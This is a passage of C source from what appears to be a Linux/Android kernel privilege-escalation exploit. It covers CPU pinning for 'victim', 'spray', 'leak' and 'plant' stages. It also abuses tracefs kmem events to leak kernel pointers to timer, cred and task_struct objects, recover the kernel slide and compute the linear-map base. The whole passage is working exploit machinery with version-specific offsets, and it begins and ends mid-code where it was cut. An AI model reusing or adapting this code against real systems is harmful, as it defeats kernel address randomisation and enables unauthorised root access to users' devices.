    return pin_at(req, pinning_planned_cpu(&g_layout, req), who);
}

/* A mask pin: the thread may run on any active member; returns the CPU it
 * actually reports (or -1).  Used by the logger/leak, whose readers follow
 * the actual CPU. */
static int pin_mask(const int *mask, int n, const char *who)
{
    cpu_set_t set;

    if (n <= 0)
        return -1;
    CPU_ZERO(&set);
    for (int i = 0; i < n; i++)
        CPU_SET(mask[i], &set);
    if (sched_setaffinity(0, sizeof(set), &set))
    {
        logf("[cpu] %s: mask refused (%s)\n", who, strerror(errno));
        return -1;
    }
    return sched_getcpu();
}

/*
 * Derive the layout from the running mask.  Each allowed CPU is probed once
 * (the pin's own read-back is the availability evidence); the victim and the
 * logger take the fastest verified CPUs, the lockers the next ones, and the
 * spray covers every verified CPU starting with the victim.
 */
static int derive_cpus(void)
{
    int trig = TRIGGER == TRIGGER_CORE_STATE ? CPU_ALLOC_TRIGGER_CORE_STATE
                                             : CPU_ALLOC_TRIGGER_KILLABLE;
    int rc;

    gather_facts();
    for (int i = 0; i < g_n_facts; i++)
    {
        const struct cpu_fact *f = &g_facts[i];

        logf("[layout] cpu%d %s freq=%lu cls=S%d probes=%d refusals=%d "
             "ctl=%d/%d/%d/%d/%d/%d samples=%d changed=%d%s\n",
             f->cpu, f->allowed ? "allowed" : "denied", f->freq,
             cpu_alloc_class(f), f->probes, f->refusals, f->ctl_present,
             f->ctl_enable, f->ctl_min, f->ctl_max, f->ctl_active,
             f->ctl_need, f->ctl_samples, f->ctl_changed,
             f->ctl_paused ? " paused" : "");
    }
    if (g_victim_pref >= 0)
        logf("[cpu] the cpu-preference argument is not applied by the allocator\n");
    memset(&g_status, 0, sizeof(g_status));
    {
        int n = 0;

        for (int i = 0; i < g_n_facts && n < CPU_ALLOC_MAX_CPUS; i++)
            g_status.cpu[n++] = g_facts[i];
        g_status.n = n;
    }
    rc = cpu_timer_layout_init(&g_layout, trig);
    if (rc != CPU_ALLOC_OK)
    {
        logf("[-] layout: %s\n", cpu_alloc_status_name(rc));
        return -1;
    }
    if (pinning_activate(&g_layout, "victim") < 0 ||
        pinning_activate(&g_layout, "logger") < 0)
    {
        logf("[-] layout: %s\n", cpu_alloc_status_name(CPU_ALLOC_E_REQUEST));
        return -1;
    }
    rc = pinning_plan_active(&g_layout, &g_status);
    if (rc != CPU_ALLOC_OK)
    {
        logf("[-] layout: %s\n", cpu_alloc_status_name(rc));
        return -1;
    }
    g_n_avail = 0;
    for (int i = 0; i < g_n_facts; i++)
        if (g_facts[i].probe_ok)
            g_avail[g_n_avail++] = g_facts[i].cpu;
    g_cpus.victim = pinning_planned_cpu(
        &g_layout, pinning_find(&g_layout, "victim"));
    g_cpus.log = pinning_planned_cpu(
        &g_layout, pinning_find(&g_layout, "logger"));
    logf("[cpu] startup victim=%d(%lu) log=%d(%lu) (verified %d)\n",
         g_cpus.victim, fact_freq(g_cpus.victim), g_cpus.log,
         fact_freq(g_cpus.log), g_n_avail);
    {
        int lg = pin_request(pinning_find(&g_layout, "logger"), "main");

        if (lg < 0)
        {
            logf("[-] layout: no logger cpu\n");
            return -1;
        }
        g_cpus.log = lg;
    }
    return 0;
}

/* The leak stage: its interval is the leak only.  The leak and the wake are
 * deactivated at the plant, so the plant reuses their CPUs; no future request
 * is reserved here (the intervals do not overlap). */
static int plan_leak_cpus(void)
{
    int rc;

    (void)pinning_activate(&g_layout, "leak");
    (void)pinning_activate(&g_layout, "wake");
    rc = pinning_plan_active(&g_layout, &g_status);
    if (rc != CPU_ALLOC_OK)
    {
        /* The wake is a spin-page hint, not a pinned role: drop it and let
         * wake_cpu() fall back to the logger rather than fail the leak. */
        int w = pinning_find(&g_layout, "wake");

        if (w >= 0)
        {
            (void)pinning_deactivate(&g_layout, w);
            logf("[!] layout: wake dropped (%s); it uses the logger\n",
                 cpu_alloc_status_name(rc));
            rc = pinning_plan_active(&g_layout, &g_status);
        }
    }
    if (rc != CPU_ALLOC_OK)
    {
        logf("[-] layout: leak plan failed (%s)\n", cpu_alloc_status_name(rc));
        return -1;
    }
    g_wake_cpu = pinning_planned_cpu(
        &g_layout, pinning_find(&g_layout, "wake"));
    return 0;
}

/* The plant stage: its interval starts here.  The leak and the wake ended
 * with the leak, so they are deactivated first and their CPUs are reusable;
 * the plant requests are reactivated per attempt, so a retired helper's CPU
 * is free for the next plan. */
static int plan_plant_cpus(void)
{
    static const char *const ended[] = { "leak", "wake" };
    static const char *const names[] = {
        "gate", "crash", "locker", "after-spray", "sentinel", "leader"};
    unsigned i;
    int rc;

    for (i = 0; i < sizeof(ended) / sizeof(ended[0]); i++)
    {
        int r = pinning_find(&g_layout, ended[i]);

        if (r >= 0)
            (void)pinning_deactivate(&g_layout, r);
    }
    for (i = 0; i < sizeof(names) / sizeof(names[0]); i++)
    {
        int r = pinning_find(&g_layout, names[i]);

        if (r >= 0)
            (void)pinning_deactivate(&g_layout, r);
    }
    for (i = 0; i < sizeof(names) / sizeof(names[0]); i++)
    {
        /* The gate-off diagnostic keeps the original crash-first shape: no
         * gate, and the crasher rides the victim (see crasher_fn). */
        if (!g_gate_env &&
            (strcmp(names[i], "gate") == 0 || strcmp(names[i], "crash") == 0))
            continue;
        (void)pinning_activate(&g_layout, names[i]);
    }
    rc = pinning_plan_active(&g_layout, &g_status);
    if (rc != CPU_ALLOC_OK)
    {
        logf("[-] layout: plant plan failed (%s)\n",
             cpu_alloc_status_name(rc));
        return -1;
    }
    {
        int list[LOCKERS];
        int n = mask_list(
            pinning_mask(&g_layout, pinning_find(&g_layout, "locker")), list,
            LOCKERS);

        if (n == 0)
        {
            list[0] = g_cpus.log;
            n = 1;
        }
        g_cpus.n_locker = n;
        for (int k = 0; k < n; k++)
            g_cpus.locker[k] = list[k];
    }
    g_cpus.n_spray = mask_list(
        pinning_mask(&g_layout, pinning_find(&g_layout, "after-spray")),
        g_cpus.spray, TRACE_CPUS);
    g_gate_cpu = pinning_planned_cpu(
        &g_layout, pinning_find(&g_layout, "gate"));
    g_crash_cpu = pinning_planned_cpu(
        &g_layout, pinning_find(&g_layout, "crash"));
    logf("[cpu] layout victim=%d(%lu) log=%d(%lu) lockers=", g_cpus.victim,
         fact_freq(g_cpus.victim), g_cpus.log, fact_freq(g_cpus.log));
    for (int k = 0; k < g_cpus.n_locker; k++)
        logf("%s%d", k ? "," : "", g_cpus.locker[k]);
    logf(" gate=%d crash=%d wake=%d spray=", g_gate_cpu, g_crash_cpu, g_wake_cpu);
    for (int k = 0; k < g_cpus.n_spray; k++)
        logf("%s%d", k ? "," : "", g_cpus.spray[k]);
    logf("\n");
    return 0;
}

static unsigned u32(const unsigned char *b, size_t o)
{
    unsigned v;
    memcpy(&v, b + o, 4);
    return v;
}
static unsigned long long u64(const unsigned char *b, size_t o)
{
    unsigned long long v;
    memcpy(&v, b + o, 8);
    return v;
}

static void enable_events(void)
{
    /* The write result was ignored before: a rejected enable line (the
     * rss_stat trigger is the only way the non-root path turns an event on)
     * surfaced later only as "no records", indistinguishable from a read
     * problem. Log the failure with its errno; the success path stays quiet
     * and the post-calibration state dump shows what is actually armed. */
    static const struct
    {
        const char *name;
        const char *write;
    } evs[] = {
        {"kmem_cache_alloc", "enable_event:kmem:kmem_cache_alloc\n"},
        {"mm_page_free", "enable_event:kmem:mm_page_free\n"},
        {"mm_page_alloc", "enable_event:kmem:mm_page_alloc\n"},
    };
    for (unsigned i = 0; i < sizeof(evs) / sizeof(evs[0]); i++)
        if (trace_slide_enable_event(evs[i].write) != 0)
            logf("[trace] enable_event %s write failed errno=%d\n",
                 evs[i].name, errno);
}

static void drain_cpu(int cpu)
{
    trace_slide_drain_cpu(cpu);
}
/* A tracefs reset needs an O_TRUNC open: the trace file's write handler is a
 * no-op stub, and only tracing_open() performs the reset. */
static void trace_clear(void)
{
    if (trace_slide_clear() != 0)
        logf("[trace] clear failed errno=%d\n", errno);
}

static void trace_start(void)
{
    if (trace_slide_tracing_on(0) != 0)
        logf("[trace] tracing_on=0 failed errno=%d\n", errno);
    trace_clear();
    /* The victim's CPU carries the target's records; the logger's carries
     * the tool's own probes (page-type ids, base calibration). */
    drain_cpu(g_cpus.victim);
    if (g_cpus.log != g_cpus.victim)
        drain_cpu(g_cpus.log);
    if (trace_slide_tracing_on(1) != 0)
        logf("[trace] tracing_on=1 failed errno=%d\n", errno);
}
static void trace_stop(void)
{
    if (trace_slide_tracing_on(0) != 0)
        logf("[trace] tracing_on=0 (stop) failed errno=%d\n", errno);
}

/*
 * The per-CPU ring buffers boot at one 4 KiB page and expand only when an
 * event's enable file, buffer_size_kb, a snapshot or trace_printk is used
 * (tracing_update_buffers()). enable_events() enables the events through the
 * rss_stat trigger path, which does not expand them, so a cold boot (no
 * atrace/perfetto before this run) leaves the tool recording into a page:
 * the page churn's alloc/free records cannot coexist, and the calibration's
 * order-1 page_alloc records are evicted. Size the buffers first.
 */
/* The readback is a bare decimal only when every CPU's buffer has one size
 * and ring_buffer_expanded is set; unexpanded prints "1 (expanded: 1408)" and
 * heterogeneous prints "X". trace_slide_parse_kb accepts only a single
 * decimal integer. */
static void trace_buffer_prepare(void)
{
    /* Diagnostic tuning (like TIMER_SPRAY_*): the bare guest boots with a
     * tiny ring and some host harnesses want a larger one than the product
     * default; the product path keeps 2048. */
    char want[32] = "2048";
    int write_rc = 0;
    unsigned long kb;
    {
        const char *e = getenv("TIMER_TRACE_KB");
        int v = e ? atoi(e) : 0;

        if (v >= 1024 && v <= 1048576)
            snprintf(want, sizeof want, "%d", v);
    }

    kb = trace_slide_prepare_buffer(atoi(want), &write_rc);
    if (kb >= 1024)
    {
        logf("[trace] buffer_size_kb=%lu%s\n", kb,
             write_rc != 0 ? " (write refused; already expanded)" : "");
        return;
    }
    logf("[!] trace: buffer_size_kb not expanded (write=%s readback=%s); "
         "the ring may stay at one page per CPU and pairing/calibration "
         "may find no records\n",
         write_rc != 0 ? "failed" : "ok", kb ? "ok" : "unreadable");
}

static long read_cpu(int cpu, unsigned char *buf, size_t cap)
{
    return trace_slide_read_cpu(cpu, buf, cap);
}

/*
 * Best-effort trace health: the per-CPU byte counters.  A nonzero drop or
 * overrun means the verdict is being drawn from an incomplete record; the
 * field is cumulative since the buffer was created, so read it as a health
 * line, not a per-attempt count.  The stats file is root:readtracefs; a
 * context that cannot read it gets -1 and no numbers.
 */
static long trace_stat(int cpu, const char *field)
{
    char path[160], line[160];
    size_t fl = strlen(field);
    FILE *fp;
    long v = -1;

    snprintf(path, sizeof path, TR "/per_cpu/cpu%d/stats", cpu);
    fp = fopen(path, "r");
    if (!fp)
        return -1;
    while (fgets(line, sizeof line, fp))
    {
        if (!strncmp(line, field, fl) && line[fl] == ':')
        {
            v = atol(line + fl + 1);
            break;
        }
    }
    fclose(fp);
    return v;
}

static int is_kernel_ptr(unsigned long long v)
{
    return (v >> 48) == 0xffffULL;
}

/*
 * Raw ftrace field layout (per-boot ids have no readable metadata):
 *   kmem_cache_alloc: [i-4] pid, [i] site, [i+8] ptr, [i+16] req, [i+24] alloc
 *   mm_page_alloc/free: [i-8] type, [i-4] pid, [i] pfn, [i+8] order
 */
static int scan_timer_allocs(const unsigned char *b, size_t n, int pid,
                             unsigned long long *out, int max,
                             unsigned long long *first_site)
{
    int cnt = 0;

    for (size_t i = 8; i + 40 <= n; i += 4)
    {
        unsigned long long site, ptr;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        if ((site & TIMER_MATCH_MASK) != expected_low21(TIMER_SITE_LOW21))
            continue;
        ptr = u64(b, i + 8);
        /*
         * Either field may carry the profile's size: SLUB reports the
         * request in bytes_req and the slab object size in bytes_alloc,
         * and they differ where the freelist word sits past the object
         * (5.10.136: 264/272).  Same rule as scan_task_allocs. The 6.18
         * __string(name) record shifts both fields 8 bytes later.
         */
        if ((u64(b, i + 16) != TIMER_ALLOC &&
             u64(b, i + 24) != TIMER_ALLOC &&
             u64(b, i + 32) != TIMER_ALLOC) || !is_kernel_ptr(ptr))
            continue;
        if (!cnt && first_site)
            *first_site = site;
        if (cnt < max)
            out[cnt++] = ptr;
    }
    return cnt;
}

/*
 * Relaxed candidate scan for the slide bootstrap: no site-low21 filter.
 * Counts same-pid kmem_cache_alloc records whose object size equals
 * TIMER_ALLOC and whose call site passes the arm64 slide invariant
 * (page-aligned delta from STATIC_TIMER_SITE), bucketed by full site.
 * Returns the number of plausible candidate records; sets *overflow when
 * more distinct sites appear than buckets.
 */
static int scan_slide_candidates(const unsigned char *b, size_t n, int pid,
                                 struct timer_slide_bucket *buckets,
                                 int max_buckets, int *n_buckets, int *overflow)
{
    const uint64_t sizes[] = {TIMER_ALLOC};

    return trace_slide_scan_sites(b, n, pid, STATIC_TIMER_SITE, sizes, 1, 0,
                                  buckets, max_buckets, n_buckets, overflow);
}

/*
 * kmem_cache_alloc record payload (ptr is at i in scan_cred_allocs, at i+8
 * in the scanners). Older kernels carry bytes_req/bytes_alloc immediately
 * after ptr; 6.18 inserts `__string(name, s->name)` (a 4-byte data_loc and
 * padding) before them, moving both 8 bytes later.
 */
static int cred_sizes_at(const unsigned char *b, size_t ptr_pos)
{
    if (u64(b, ptr_pos + 8) == CRED_REQ &&
        u64(b, ptr_pos + 16) == CRED_ALLOC)
        return 1;
    return u64(b, ptr_pos + 16) == CRED_REQ &&
           u64(b, ptr_pos + 24) == CRED_ALLOC;
}

static int scan_cred_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *site_out,
                            unsigned long long *ptr_out)
{
    int found = 0;

    for (size_t i = 16; i + 32 <= n; i += 4)
    {
        unsigned long long site, ptr;

        if (u32(b, i - 12) != (unsigned)pid)
            continue;
        ptr = u64(b, i);
        if (!is_kernel_ptr(ptr) || !cred_sizes_at(b, i))
            continue;
        site = u64(b, i - 8);
        if (!is_kernel_ptr(site))
            continue;
        if (!found)
        {
            *site_out = site;
            *ptr_out = ptr;
        }
        found++;
    }
    return found;
}

static int scan_task_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *out)
{
    int found = 0;

    for (size_t i = 8; i + 40 <= n; i += 4)
    {
        unsigned long long site, ptr, req, alloc, req2, alloc2;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        if ((site & TIMER_MATCH_MASK) != expected_low21(COPY_PROCESS_LOW21))
            continue;
        ptr = u64(b, i + 8);
        req = u64(b, i + 16);
        alloc = u64(b, i + 24);
        /* 6.18 inserts __string(name) before the sizes. */
        req2 = u64(b, i + 24);
        alloc2 = u64(b, i + 32);
        if (!is_kernel_ptr(ptr))
            continue;
        /* The profile's task_alloc_size is the only accepted task_struct
         * allocation size: a mismatch fails the leak closed (no fallback). */
        if (req != TASK_ALLOC_BYTES && alloc != TASK_ALLOC_BYTES &&
            req2 != TASK_ALLOC_BYTES && alloc2 != TASK_ALLOC_BYTES)
            continue;
        *out = ptr;
        found++;
    }
    return found;
}

/*
 * TIMER_DIAG_TASK=1: print the parent's allocations in the task-struct size
 * range (and any record whose low21 matches the expected site), so the
 * task-leak derivation can be checked against the runtime record shape without
 * a compiled-in guess.
 */
static void diag_task_scan(const unsigned char *b, size_t n, int pid)
{
    const unsigned long long want = expected_low21(COPY_PROCESS_LOW21);
    int shown = 0, hits = 0;
    int low_hits = 0, size_hits = 0;

    for (size_t i = 8; i + 40 <= n; i += 4)
    {
        unsigned long long site, ptr, req, alloc, low;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        ptr = u64(b, i + 8);
        req = u64(b, i + 16);
        alloc = u64(b, i + 24);
        if (!is_kernel_ptr(ptr))
            continue;
        if ((req == 0 || (req > 65536 && alloc <= 65536)) &&
            u64(b, i + 24) <= 65536)
        {
            req = u64(b, i + 24);
            alloc = u64(b, i + 32);
        }
        low = site & TIMER_MATCH_MASK;
        if (low == want)
            low_hits++;
        if (req >= 4000 && req <= 8192)
            size_hits++;
        if (low != want &&
            !(req >= 4000 && req <= 8192) &&
            !(alloc >= 4000 && alloc <= 8192))
            continue;
        hits++;
        if (shown < 48)
        {
            logf("[diag-task] low21=%#llx req=%llu alloc=%llu ptr=%#llx%s%s\n",
                 low, req, alloc, ptr,
                 low == want ? " low-match" : "",
                 (req == TASK_ALLOC_BYTES || alloc == TASK_ALLOC_BYTES) ? " size-match" : "");
            shown++;
        }
    }
    logf("[diag-task] pid=%d want_low21=%#llx want_size=%llu shown=%d hits=%d "
         "low_hits=%d size_hits=%d slide_low21=%#llx\n",
         pid, want, TASK_ALLOC_BYTES, shown, hits, low_hits, size_hits,
         g_slide_low21);
}


static int scan_page_free(const unsigned char *b, size_t n,
                          unsigned long long pfn)
{
    if (!g_t_page_free)
        return 0;
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        if (u64(b, i) != pfn || (int)u32(b, i + 8) != 1)
            continue;
        if ((u32(b, i - 8) & 0xffff) == g_t_page_free)
            return 1;
    }
    return 0;
}

struct page_pair
{
    unsigned long long pfn;
    unsigned first_type, second_type;
    unsigned long long first_pos, second_pos;
    unsigned hits;
};

/*
 * The kernel publishes each trace event's id in tracefs.  Reading it directly
 * is exact; the pairing below is the fallback for when the id file is not
 * readable by this context (it is root:readtracefs and some ROMs narrow it).
 * The pairing alone is not trustworthy: an unrelated event whose record
 * carries a pfn-shaped field can win a handful of pfns (6.6.66: the tool
 * scanned for sched_move_numa, id 113, as the page-free event).
 */
static int read_event_id(const char *name, unsigned *out)
{
    char path[160], buf[32];
    int fd;
    ssize_t r;

    snprintf(path, sizeof path, TR "/events/kmem/%s/id", name);
    fd = open(path, O_RDONLY);
    if (fd < 0)
        return -1;
    r = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (r <= 0)
        return -1;
    buf[r] = 0;
    *out = (unsigned)strtoul(buf, NULL, 10);
    return *out ? 0 : -1;
}

/*
 * Page event ids are assigned at boot; the id files are the primary source
 * (see read_event_id).  The fallback allocates/frees anonymous pages and
 * pairs the same pfn: first alloc, then free.
 */
static int discover_page_types(unsigned char *raw)
{
    struct page_pair pairs[2048];
    int np = 0, me = getpid();
    size_t len = 1024 * PAGE;
    unsigned char *m;
    long n;
    int d0 = -1, d1 = -1;

    trace_stop();
    trace_clear();
    for (int c = 0; c < 8; c++)
        drain_cpu(c);
    trace_start();
    d0 = sched_getcpu();
    m = mmap(NULL, len, PROT_READ | PROT_WRITE,
             MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (m == MAP_FAILED)
    {
        trace_stop();
        return -1;
    }
    for (size_t i = 0; i < len; i += PAGE)
        m[i] = 1;
    munmap(m, len);
    usleep(30000);
    d1 = sched_getcpu();
    trace_stop();

    /* The probe pages were touched by this (logger) thread; read the CPU(s)
     * it actually ran on across the churn. */
    n = read_cpu(d0, raw, 24u << 20);
    if (d1 != d0)
    {
        size_t off = n > 0 ? (size_t)n : 0;
        long n2 = read_cpu(d1, raw + off, (32u << 20) - off);

        if (n2 > 0)
            n += n2;
    }
    if (n <= 0)
        return -1;
    for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
    {
        unsigned long long pfn = u64(raw, i);
        unsigned order, type;

        if (pfn >= (1ULL << 26))
            continue;
        order = u32(raw, i + 8);
        if (order > 10)
            continue;
        if (u32(raw, i - 4) != (unsigned)me)
            continue;
        type = u32(raw, i - 8) & 0xffff;
        if (!type || type > 1024)
            continue;
        for (int k = 0; k < np; k++)
        {
            if (pairs[k].pfn == pfn)
            {
                if (!pairs[k].first_type)
                {
                    pairs[k].first_type = type;
                    pairs[k].first_pos = i;
                }
                else if (!pairs[k].second_type &&
                         type != pairs[k].first_type)
                {
                    pairs[k].second_type = type;
                    pairs[k].second_pos = i;
                }
                pairs[k].hits++;
                goto next;
            }
        }
        if (np < 2048)
        {
            pairs[np].pfn = pfn;
            pairs[np].first_type = type;
            pairs[np].first_pos = i;
            pairs[np].hits = 1;
            np++;
        }
    next:;
    }

    {
        struct
        {
            unsigned a, b;
            int cnt;
        } tp[512];
        int ntp = 0, best_cnt = 0;
        unsigned t1 = 0, t2 = 0;
        unsigned vote_a = 0, vote_b = 0;

        /*
         * Select by how many pfns carry the same unordered type pair, not by
         * one pfn's hit count: the real alloc/free pair appears across the
         * whole test, while a coincidental pfn-shaped field in an unrelated
         * event appears on a handful of pfns.
         */
        for (int k = 0; k < np; k++)
        {
            unsigned a = pairs[k].first_type, b = pairs[k].second_type;
            unsigned lo, hi;
            int j;

            if (!a || !b || a == b)
                continue;
            lo = a < b ? a : b;
            hi = a < b ? b : a;
            for (j = 0; j < ntp; j++)
                if (tp[j].a == lo && tp[j].b == hi)
                {
                    tp[j].cnt++;
                    break;
                }
            if (j == ntp && ntp < (int)(sizeof(tp) / sizeof(tp[0])))
            {
                tp[ntp].a = lo;
                tp[ntp].b = hi;
                tp[ntp].cnt = 1;
                ntp++;
            }
        }
        for (int j = 0; j < ntp; j++)
            if (tp[j].cnt > best_cnt)
            {
                best_cnt = tp[j].cnt;
                t1 = tp[j].a;
                t2 = tp[j].b;
            }
        if (!t1 || !t2)
        {
            logf("[-] page event ids not found (records=%zu pairs=%d)\n",
                 (size_t)n, np);
            return -1;
        }
        /*
         * The first/second sighting is not the alloc/free order: a page can
         * be freed and reallocated inside the window, and which record the
         * ring keeps first varies per boot.  Decide by direction: across
         * every pair that contains the two ids, the type that is seen first
         * more often is the allocation (the churn allocates, then frees).
         */
        for (int k = 0; k < np; k++)
        {
            unsigned long long pos_a = 0, pos_b = 0;
            int has_a = 0, has_b = 0;

            if (pairs[k].first_type == t1)
            {
                pos_a = pairs[k].first_pos;
                has_a = 1;
            }
            if (pairs[k].second_type == t1)
            {
                pos_a = pairs[k].second_pos;
                has_a = 1;
            }
            if (pairs[k].first_type == t2)
            {
                pos_b = pairs[k].first_pos;
                has_b = 1;
            }
            if (pairs[k].second_type == t2)
            {
                pos_b = pairs[k].second_pos;
                has_b = 1;
            }
            if (has_a && has_b)
            {
                if (pos_a < pos_b)
                    vote_a++;
                else if (pos_b < pos_a)
                    vote_b++;
            }
        }
        if (vote_b > vote_a)
        {
            g_t_page_alloc = t2;
            g_t_page_free = t1;
        }
        else
        {
            g_t_page_alloc = t1;
            g_t_page_free = t2;
        }
        /*
         * Below the guard the pairing is not evidence: keep the alloc id
         * (the hit gate needs one positive event) and disable the free gate
         * rather than scan for a wrong event.  A disabled free gate costs
         * the phase-2 release; it must never cost a bad verdict.
         */
        if (best_cnt < 16 || best_cnt * 4 < np)
        {
            logf("[ids] page_alloc=%u page_free=%u pairs=%d votes=%u/%u "
                 "source=pairing weak=%d; free gate disabled\n",
                 g_t_page_alloc, g_t_page_free, np, vote_a, vote_b, best_cnt);
            g_t_page_free = 0;
            return 0;
        }
        logf("[ids] page_alloc=%u page_free=%u pairs=%d votes=%u/%u "
             "source=pairing strong=%d\n",
             g_t_page_alloc, g_t_page_free, np, vote_a, vote_b, best_cnt);
    }
    return 0;
}

/*
 * The id files are exact; the pairing is the fallback.  The discovery always
 * runs, even when the id files are readable: its page churn and trace cycle
 * are the warm-up the plant was measured with, and skipping it changed the
 * trigger's landing rate (0/12 with the id file read first against a landing
 * on the same-boot old-build control).  The ids are overridden afterwards.
 */
static int init_page_ids(unsigned char *raw)
{
    unsigned a = 0, f = 0;
    int ha = read_event_id("mm_page_alloc", &a) == 0;
    int hf = read_event_id("mm_page_free", &f) == 0;
    int rc = discover_page_types(raw);

    if (ha && hf && a != f)
    {
        logf("[ids] page_alloc=%u page_free=%u source=idfile "
             "(pairing was %u/%u)\n", a, f, g_t_page_alloc, g_t_page_free);
        g_t_page_alloc = a;
        g_t_page_free = f;
        return 0;
    }
    if (rc != 0)
    {
        logf("[-] no page event ids (pairing unreachable and no id files)\n");
        return rc;
    }
    logf("[ids] id files unreadable (alloc=%d free=%d); keeping pairing\n",
         ha, hf);
    if (ha)
    {
        /* Keep the known alloc id (the hit gate needs it); the pairing's
         * other id is the free type unless the pairing was weak and
         * disabled the free gate. */
        if (g_t_page_alloc != a)
        {
            if (g_t_page_free == a)
                g_t_page_free = g_t_page_alloc;
            g_t_page_alloc = a;
        }
    }
    if (hf && g_t_page_free != f)
        g_t_page_free = f;
    return 0;
}

/*
 * Vote the linear-map base from the target's timer slabs and same-PID order-1
 * page_alloc pfns.  Partial-slab pairings are noise; the true base wins by
 * roughly one vote per slab.
 */
struct base_slot
{
    unsigned long long key;
    int cnt;
};

static unsigned long long plant_base(const unsigned char *b, size_t n, int pid,
                                     const unsigned long long *ptrs, int nrec,
                                     int *out_slabs, int *out_pfns)
{
    enum
    {
        MAXS = 256,
        MAXP = 512,
        HBITS = 16,
        HSIZE = 1 << HBITS
    };
    unsigned long long slabs[MAXS], pfns[MAXP];
    static struct base_slot tab[HSIZE];
    int ns = 0, np = 0;
    unsigned long long best_base = 0, best_cnt = 0;

    memset(tab, 0, sizeof(tab));
    for (int i = 0; i < nrec && ns < MAXS; i++)
    {
        unsigned long long s = ptrs[i] & ~0x1fffULL;
        int dup = 0;

        for (int j = 0; j < ns; j++)
            if (slabs[j] == s)
            {
                dup = 1;
                break;
            }
        if (!dup)
            slabs[ns++] = s;
    }
    for (size_t i = 16; i + 12 <= n && np < MAXP; i += 4)
    {
        unsigned long long pfn = u64(b, i);
        int dup = 0;

        if (pfn >= (1ULL << 26) || (int)u32(b, i + 8) != 1 ||
            u32(b, i - 4) != (unsigned)pid ||
            (u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        for (int j = 0; j < np; j++)
            if (pfns[j] == pfn)
            {
                dup = 1;
                break;
            }
        if (!dup)
            pfns[np++] = pfn;
    }
    for (int i = 0; i < ns; i++)
    {
        for (int j = 0; j < np; j++)
        {
            unsigned long long base = slabs[i] - (pfns[j] << 12);
            unsigned h = (unsigned)((base >> 12) * 2654435761u) &
                         (HSIZE - 1);

            for (int k = 0; k < 64; k++, h = (h + 1) & (HSIZE - 1))
            {
                if (!tab[h].key)
                {
                    tab[h].key = base;
                    tab[h].cnt = 1;
                    break;
                }
                if (tab[h].key == base)
                {
                    tab[h].cnt++;
                    break;
                }
            }
        }
    }
    for (int i = 0; i < HSIZE; i++)
        if (tab[i].key && (unsigned long long)tab[i].cnt > best_cnt)
        {
            best_cnt = tab[i].cnt;
            best_base = tab[i].key;
        }
    *out_slabs = ns;
    *out_pfns = np;
    return best_cnt >= 8 ? best_base : 0;
}

/* Read one small tracefs file and log it on one line (newlines shown as '|').
 * Called only from the calibration-failure path, with tracing already off and
 * the raw buffer already in memory, so the opens cannot perturb the record. */
static void log_trace_file(const char *label, const char *rel)
{
    char path[160], buf[192];
    int fd;
    ssize_t r;

    snprintf(path, sizeof path, TR "/%s", rel);
    fd = open(path, O_RDONLY);
    if (fd < 0)
    {
        logf("[trace] %s=<open errno=%d>\n", label, errno);
        return;
    }
    r = read(fd, buf, sizeof(buf) - 1);
    if (r < 0)
    {
        int e = errno;

        close(fd);
        logf("[trace] %s=<read errno=%d>\n", label, e);
        return;
    }
    close(fd);
    buf[r] = 0;
    for (ssize_t i = 0; i < r; i++)
        if (buf[i] == '\n' || buf[i] == '\r' || buf[i] == '\t')
            buf[i] = '|';
    logf("[trace] %s=\"%s\"\n", label, buf);
}

/* Base-calibration diagnostics for the slab_recs=0 failure: count what the
 * raw buffer actually held for this pid. Only the three kmem events are
 * enabled for this window, and a kmem record carries an image-text pointer in
 * the call_site field where a page record carries a small pfn, so the two are
 * separable without readable event-id files. The counts tell "the event did
 * not fire" (kmem_recs=0) apart from "fired but filtered" (low21/size hits). */
static void log_calibration_records(const unsigned char *b, size_t n, int pid,
                                    long raw_bytes, int d0, int d1, int made)
{
    const unsigned long long want_site = expected_low21(TIMER_SITE_LOW21);
    const unsigned long long want_size = TIMER_ALLOC;
    struct sample
    {
        unsigned long long low, req, alloc;
    } sample[4];
    int n_sample = 0, pid_recs = 0, kmem_recs = 0, low_hits = 0, size_hits = 0,
        both_hits = 0;

    for (size_t i = 8; i + 40 <= n; i += 4)
    {
        unsigned long long site, ptr, req, alloc, third, low;
        int low_ok, size_ok, dup;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        pid_recs++;
        site = u64(b, i);
        ptr = u64(b, i + 8);
        if (!is_kernel_ptr(site) || !is_kernel_ptr(ptr))
            continue;
        kmem_recs++;
        req = u64(b, i + 16);
        alloc = u64(b, i + 24);
        third = u64(b, i + 32);
        low = site & TIMER_MATCH_MASK;
        low_ok = low == want_site;
        size_ok = req == want_size || alloc == want_size || third == want_size;
        low_hits += low_ok;
        size_hits += size_ok;
        both_hits += low_ok && size_ok;
        for (dup = 0; dup < n_sample; dup++)
            if (sample[dup].low == low && sample[dup].req == req &&
                sample[dup].alloc == alloc)
                break;
        if (dup == n_sample && n_sample < 4)
        {
            sample[n_sample].low = low;
            sample[n_sample].req = req;
            sample[n_sample].alloc = alloc;
            n_sample++;
        }
    }
    logf("[base] diag raw=%ld d0=%d d1=%d made=%d pid_recs=%d kmem_recs=%d "
         "low21_hits=%d size_hits=%d both=%d want_low21=%#llx want_size=%llu "
         "slide_low21=%#llx\n",
         raw_bytes, d0, d1, made, pid_recs, kmem_recs, low_hits, size_hits,
         both_hits, want_site, want_size, g_slide_low21);
    for (int k = 0; k < n_sample; k++)
        logf("[base] diag sample low21=%#llx req=%llu alloc=%llu\n",
             sample[k].low, sample[k].req, sample[k].alloc);
}

static unsigned long long calibrate_base(unsigned char *raw)
{
    unsigned long long hist[64] = {0}, hcnt[64] = {0};
    unsigned long long recent[64];
    unsigned long long ptrs[512];
    int hc = 0, rn = 0, made = 0, me = getpid();
    int c = 0;
    long n;
    int d0 = -1, d1 = -1;

    trace_start();
    d0 = sched_getcpu();
    made = trace_slide_timer_burst(512);
    usleep(3000);
    d1 = sched_getcpu();
    trace_stop();
